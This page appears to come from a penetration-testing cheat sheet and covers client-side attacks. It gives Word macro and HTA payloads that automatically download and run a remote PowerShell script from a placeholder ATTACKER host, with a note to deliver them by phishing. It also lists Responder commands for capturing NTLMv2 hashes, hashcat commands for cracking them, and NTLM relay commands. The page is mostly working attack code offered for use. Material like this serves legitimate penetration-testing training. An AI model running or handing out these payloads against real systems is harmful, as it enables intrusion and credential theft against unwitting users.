# 07 — Client-Side Attacks

[← Back to index](README.md)

## 7.1 Malicious Documents — Macro Payload

```vba
' Word macro payload (VBA)
' Insert -> Module -> paste:
Sub AutoOpen()
    Shell "powershell -ep bypass -c IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/shell.ps1')"
End Sub

' Or using WScript.Shell
Sub AutoOpen()
    Dim ws As Object
    Set ws = CreateObject("WScript.Shell")
    ws.Run "cmd /c powershell -ep bypass -w hidden -c IEX(iwr -useb 'http://ATTACKER/shell.ps1')"
End Sub
```

## 7.2 HTA File Attack

```bash
# HTA file — runs VBScript/JScript in Windows
cat > payload.hta << 'EOF'
<html>
<head><script language='VBScript'>
Set ws = CreateObject("WScript.Shell")
ws.Run "cmd /c powershell -ep bypass -c IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/shell.ps1')"
self.close
</script></head>
<body></body>
</html>
EOF

# Host and deliver via email/phishing link
python3 -m http.server 80
```

## 7.3 Capturing Credentials — Responder

```bash
# Responder — capture NTLMv2 hashes via LLMNR/NBT-NS poisoning
sudo responder -I eth0 -rdwv

# View captured hashes
ls /usr/share/responder/logs/
cat /usr/share/responder/logs/SMB-NTLMv2-*.txt

# Crack with hashcat
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt

# NTLM relay (when SMB signing disabled)
impacket-ntlmrelayx -tf targets.txt -smb2support
sudo responder -I eth0 -rdwv
```

---

[← Prev: 06 — SQL Injection](07-sql-injection.md) | [Next: 08 — File Transfers →](09-file-transfers.md)
